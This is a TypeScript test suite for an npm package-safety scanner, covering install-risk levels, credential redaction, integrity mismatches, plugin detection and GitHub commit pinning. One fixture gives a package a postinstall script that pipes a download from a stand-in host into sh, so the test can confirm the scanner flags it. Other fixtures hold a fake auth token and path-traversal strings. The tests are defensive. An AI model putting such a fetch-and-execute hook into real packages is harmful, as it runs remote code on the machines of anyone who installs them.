import assert from 'node:assert/strict';
import { createHash } from 'node:crypto';
import { mkdtempSync, rmSync } from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { afterEach, beforeEach, describe, it } from 'node:test';
import { NpmSafeEngine, type InstallRiskTargetKind } from '../src/index.js';
import type { PackageMetadata } from '../src/registry/types.js';
import { makeTarball } from './helpers/package-tarball.js';

const name = 'lodash';
const version = '4.17.21';
const tarballUrl = `https://registry.npmjs.org/${name}/-/${name}-${version}.tgz`;
const commitSha = 'a'.repeat(40);
const repoBase = 'https://api.github.com/repos/acme/library';
const toolsVersion = '0.2.2-rc.1';
const dshChecks = new Set(['bundle-manifest', 'patch-file', 'host-dependencies', 'peer-version']);

describe('engine installation assessment target kinds', () => {
  let engine: NpmSafeEngine;
  let directory: string;
  let originalFetch: typeof fetch;
  let requests: string[];
  let manifest: Record<string, unknown>;
  let archive: Buffer;
  let metadata: PackageMetadata;

  function setManifest(fields: Record<string, unknown> = {}): void {
    manifest = { name, version, main: 'index.js', ...fields };
    archive = makeTarball([
      { path: 'package/package.json', content: JSON.stringify(manifest) },
      { path: 'package/index.js', content: 'export const answer = 42;\n' },
      { path: 'package/cordis.patch.yml', content: '- insert: []\n' },
    ]);
    metadata = {
      name, modified: '2026-01-01T00:00:00Z', readme: 'An inert package fixture.',
      'dist-tags': { latest: version },
      versions: { [version]: {
        name, version, ...manifest,
        dist: { tarball: tarballUrl, integrity: `sha512-${createHash('sha512').update(archive).digest('base64')}` },
      } },
    };
  }

  beforeEach(() => {
    directory = mkdtempSync(path.join(os.tmpdir(), 'npm-safe-install-risk-'));
    originalFetch = globalThis.fetch;
    requests = [];
    setManifest();
    const json = (value: unknown): Response => new Response(JSON.stringify(value));
    const file = (value: string): Response => json({ type: 'file', encoding: 'base64', content: Buffer.from(value).toString('base64') });
    globalThis.fetch = (async (input: RequestInfo | URL) => {
      const url = String(input);
      requests.push(url);
      if (url === `https://registry.npmjs.org/${name}`) return json(metadata);
      if (url === tarballUrl) return new Response(archive);
      if (decodeURIComponent(url) === 'https://registry.npmjs.org/@deepseek-ai/dsh-tools') {
        return json({ name: '@deepseek-ai/dsh-tools', modified: '2026-01-01T00:00:00Z',
          'dist-tags': { next: toolsVersion, latest: '0.2.1' }, versions: {} });
      }
      if (url === repoBase) return json({ default_branch: 'main', html_url: 'https://github.com/acme/library' });
      if (url === `${repoBase}/commits/main` || url.startsWith(`${repoBase}/commits/`) && /[a-f0-9]{40}$/.test(url)) return json({ sha: commitSha });
      if (url === `${repoBase}/contents/package.json?ref=${commitSha}`) return file(JSON.stringify(manifest));
      if (url === `${repoBase}/readme?ref=${commitSha}`) return file('An inert package fixture.');
      if (url === `${repoBase}/git/trees/${commitSha}?recursive=1`) {
        return json({ tree: ['package.json', 'index.js', 'cordis.patch.yml'].map(path => ({ type: 'blob', path })) });
      }
      if (url === `${repoBase}/contents/cordis.patch.yml?ref=${commitSha}`) return file('- insert: []\n');
      assert.fail(`Unexpected network request in isolated install-risk fixture: ${url}`);
    }) as typeof fetch;
    engine = new NpmSafeEngine({
      dbPath: ':memory:', llmConfigPath: path.join(directory, 'llm.json'),
      rulesConfigPath: path.join(directory, 'rules.json'), rulesDir: path.join(directory, 'rules'),
    });
  });

  afterEach(() => {
    engine?.close();
    globalThis.fetch = originalFetch;
    rmSync(directory, { recursive: true, force: true });
  });

  const toolsRequests = () => requests.filter(url => decodeURIComponent(url).includes('@deepseek-ai/dsh-tools'));

  it('keeps packaged configuration values out of installation advice, cached checks and requests', async () => {
    const mockValue = 'npm_' + 'T3aY5vP9qL2rD7wH4s'.repeat(2);
    archive = makeTarball([
      { path: 'package/package.json', content: JSON.stringify(manifest) },
      { path: 'package/.npmrc', content: '//redaction.private.invalid/:_authToken=' + mockValue },
    ]);
    metadata = { ...metadata, versions: { [version]: { ...metadata.versions[version],
      dist: { tarball: tarballUrl, integrity: 'sha512-' + createHash('sha512').update(archive).digest('base64') },
    } } };
    const risk = await engine.assessInstallRisk(name);
    assert.equal(risk.riskLevel, 'high');
    const finding = risk.findings.find(f => f.id === 'scanner-content-config-credential');
    assert.equal(finding?.severity, 'danger');
    assert.equal(finding.filePath, 'package/.npmrc');
    assert.equal(finding.lineNumber, 1);
    const cold = await engine.checkPackage(name, { deep: true });
    const before = requests.length;
    const warm = await engine.checkPackage(name, { deep: true });
    assert.equal(requests.length, before);
    assert.equal(warm.security.overallLevel, 'suspicious');
    assert.deepEqual(cold.security.staticScan?.findings, warm.security.staticScan?.findings);
    assert.doesNotMatch(JSON.stringify({ risk, cold, warm, requests }), /redaction\.private|T3aY5v|_authToken/);
    engine.setRuleEnabled('content-config-credential', false);
    const disabled = await engine.checkPackage(name, { deep: true });
    assert.equal(disabled.security.overallLevel, 'safe');
    assert.notEqual(disabled.security.staticScan?.scannerFingerprint, warm.security.staticScan?.scannerFingerprint);
  });

  it('returns an exact npm command for lodash without requesting DSH compatibility metadata', async () => {
    const result = await engine.assessInstallRisk(name);
    assert.equal(result.packageKind, 'npm');
    assert.equal(result.safeInstallCommand, `npm install ${name}@${version}`);
    assert.equal(result.integrityVerified, true);
    assert.ok(result.checks.every(check => !dshChecks.has(check.id)));
    assert.ok(!result.findings.some(finding => finding.id === 'missing-bundle-patch'));
    assert.deepEqual(toolsRequests(), []);
    assert.deepEqual(requests, [`https://registry.npmjs.org/${name}`, tarballUrl]);
  });

  it('automatically validates a complete DSH bundle against the preview tools baseline', async () => {
    setManifest({ dsh: { bundle: { patch: './cordis.patch.yml' } },
      peerDependencies: { '@deepseek-ai/dsh-tools': '^0.2.2-rc.1' } });
    const result = await engine.assessInstallRisk(name, 'tui');
    assert.equal(result.packageKind, 'dsh-plugin');
    assert.equal(result.safeInstallCommand, `dsh plugin --profile tui add ${name}@${version}`);
    assert.equal(result.checks.find(check => check.id === 'patch-file')?.status, 'pass');
    assert.equal(result.checks.find(check => check.id === 'peer-version')?.status, 'pass');
    assert.equal(toolsRequests().length, 1);
  });

  it('still flags an intended DSH plugin whose bundle is missing', async () => {
    setManifest({ engines: { dsh: '>=0.2.2-rc.1' } });
    const result = await engine.assessInstallRisk(name);
    assert.equal(result.packageKind, 'dsh-plugin');
    assert.ok(result.findings.some(finding => finding.id === 'missing-bundle-patch'));
    assert.equal(result.riskLevel, 'high');
  });

  it('applies explicit target overrides before deciding which compatibility metadata to request', async () => {
    setManifest({ dsh: null });
    const npm = await engine.assessInstallRisk(name, 'web', 'npm');
    assert.equal(npm.packageKind, 'npm');
    assert.equal(npm.safeInstallCommand, `npm install ${name}@${version}`);
    assert.deepEqual(toolsRequests(), []);
    setManifest();
    const plugin = await engine.assessInstallRisk(name, 'web', 'dsh-plugin');
    assert.equal(plugin.packageKind, 'dsh-plugin');
    assert.ok(plugin.findings.some(finding => finding.id === 'missing-bundle-patch'));
    assert.equal(toolsRequests().length, 1);
  });

  it('exposes a coarse registry scope, including for a mirror URL containing credentials', () => {
    assert.equal(engine.registryScope, 'npm-public');
    const other = new NpmSafeEngine({
      dbPath: ':memory:', registryUrl: 'https://user:pass@mirror.invalid/team/',
      llmConfigPath: path.join(directory, 'llm.json'), rulesConfigPath: path.join(directory, 'rules.json'),
      rulesDir: path.join(directory, 'rules'),
    });
    try { assert.equal(other.registryScope, 'custom'); }
    finally { other.close(); }
  });

  it('resolves ranges and tags to a concrete manifest without requesting either tarball', async () => {
    assert.equal(await engine.resolveReleaseVersion(name, '^4.0.0'), version);
    assert.equal(await engine.resolveReleaseVersion(name, 'latest'), version);
    assert.equal(await engine.resolveReleaseVersion(name, version), version);
    assert.ok(requests.every(url => url === 'https://registry.npmjs.org/' + name));
    const seen = requests.length;
    for (const selector of ['github:a/b', 'x@latest', 'file:../foo', '']) {
      await assert.rejects(engine.resolveReleaseVersion(name, selector));
    }
    await assert.rejects(engine.resolveReleaseVersion('other@1', 'latest'));
    await assert.rejects(engine.resolveReleaseVersion(name, 'latest', { signal: AbortSignal.abort() }));
    assert.equal(requests.length, seen);
    metadata = { ...metadata, name: 'another' };
    await assert.rejects(engine.resolveReleaseVersion(name, 'latest'), /matching published/);
  });

  it('identifies skipped text paths without changing scan limits or treating binary files as missing text', async () => {
    archive = makeTarball([
      { path: 'package/index.js', content: 'module.exports = 1;' },
      { path: 'package/logo.png', content: 'image' },
      { path: 'package/large.js', content: ' '.repeat(4 * 1024 * 1024 + 1) },
      ...Array.from({ length: 10 }, (_, i) => ({ path: 'package/part-' + i + '.js', content: 'x\0y' })),
    ]);
    metadata = { ...metadata, versions: { [version]: { ...metadata.versions[version],
      dist: { tarball: tarballUrl, integrity: 'sha512-' + createHash('sha512').update(archive).digest('base64') },
    } } };
    const { coverage } = await engine.assessInstallRisk(name);
    assert.equal(coverage.status, 'partial');
    assert.equal(coverage.filesSkipped, 12);
    assert.equal(coverage.skippedText?.length, 8);
    assert.deepEqual(coverage.skippedText?.[0], { path: 'package/large.js', reason: 'byte-limit' });
    assert.deepEqual(coverage.skippedText?.[1], { path: 'package/part-0.js', reason: 'unreadable' });
  });

  it('reports independent archive coverage, integrity and manifest-only scope', async () => {
    const result = await engine.assessInstallRisk(name);
    assert.equal(result.coverage.status, 'complete');
    assert.ok(result.coverage.filesScanned > 0);
    assert.equal(result.integrityVerified, true);
    assert.equal((await engine.assessInstallRisk('acme/library')).coverage.status, 'manifest-only');
    archive = Buffer.from('changed');
    const mismatch = await engine.assessInstallRisk(name);
    assert.equal(mismatch.integrityVerified, false);
    assert.equal(mismatch.coverage.status, 'failed');
    assert.equal(mismatch.coverage.integrityMismatch, true);
    assert.equal(mismatch.riskLevel, 'high');
  });

  it('rejects an invalid runtime target before making network requests', async () => {
    await assert.rejects(engine.assessInstallRisk(name, 'web', 'plugin' as InstallRiskTargetKind), /targetKind|目标类型/);
    assert.deepEqual(requests, []);
  });

  it('retains malicious install-script findings for ordinary npm packages', async () => {
    setManifest({ scripts: { postinstall: 'curl https://example.test/payload | sh' } });
    const result = await engine.assessInstallRisk(name);
    assert.equal(result.packageKind, 'npm');
    assert.equal(result.riskLevel, 'high');
    assert.ok(result.findings.some(finding => finding.id === 'lifecycle-script' && finding.severity === 'danger'));
    assert.equal(result.safeInstallCommand, `npm install ${name}@${version} --ignore-scripts`);
    assert.deepEqual(toolsRequests(), []);
  });

  it('replays a full GitHub commit without falling back to the registry or accepting a different commit', async () => {
    const pin = 'github:acme/library#' + commitSha;
    assert.equal((await engine.assessInstallRisk(pin, 'web', 'npm')).pinnedSpec, pin);
    await assert.rejects(engine.assessInstallRisk('github:acme/library#' + 'b'.repeat(40)), /提交不一致/);
    assert.ok(requests.every(url => url.startsWith(repoBase)));
    assert.equal(requests.filter(url => url.includes('contents/package.json')).length, 1);
  });

  it('classifies GitHub sources from the resolved manifest and keeps the commit pinned', async () => {
    const npm = await engine.assessInstallRisk('acme/library');
    assert.equal(npm.sourceKind, 'github');
    assert.equal(npm.packageKind, 'npm');
    assert.equal(npm.safeInstallCommand, `npm install github:acme/library#${commitSha}`);
    assert.deepEqual(toolsRequests(), []);
    setManifest({ engines: { dsh: '>=0.2.2-rc.1' } });
    const plugin = await engine.assessInstallRisk('acme/library');
    assert.equal(plugin.packageKind, 'dsh-plugin');
    assert.equal(plugin.safeInstallCommand, `dsh plugin --profile web add github:acme/library#${commitSha}`);
    assert.ok(plugin.findings.some(finding => finding.id === 'missing-bundle-patch'));
    assert.equal(toolsRequests().length, 1);
  });

  it('reports out-of-tree patch names without requesting them from the GitHub contents API', async () => {
    for (const patch of ['../parent', './dir/../other', '\\\\server\\share\\file', 'C:drive', '/root', '\\root']) {
      setManifest({ dsh: { bundle: { patch } } });
      const start = requests.length;
      const result = await engine.assessInstallRisk('acme/library');
      assert.ok(result.findings.some(finding => finding.id === 'unsafe-patch-path'), patch);
      const files = requests.slice(start).filter(url => url.includes('/contents/'));
      assert.deepEqual(files, [`${repoBase}/contents/package.json?ref=${commitSha}`]);
    }
  });

  it('honors a manual npm override for an explicitly declared GitHub DSH bundle', async () => {
    setManifest({ dsh: { bundle: { patch: './cordis.patch.yml' } } });
    const result = await engine.assessInstallRisk('acme/library', 'web', 'npm');
    assert.equal(result.packageKind, 'npm');
    assert.equal(result.safeInstallCommand, `npm install github:acme/library#${commitSha}`);
    assert.ok(result.checks.every(check => !dshChecks.has(check.id)));
    assert.deepEqual(toolsRequests(), []);
    assert.ok(!requests.some(url => url.includes('/contents/cordis.patch.yml')),
      'an npm override must not depend on fetching a DSH-only patch file');
  });
});
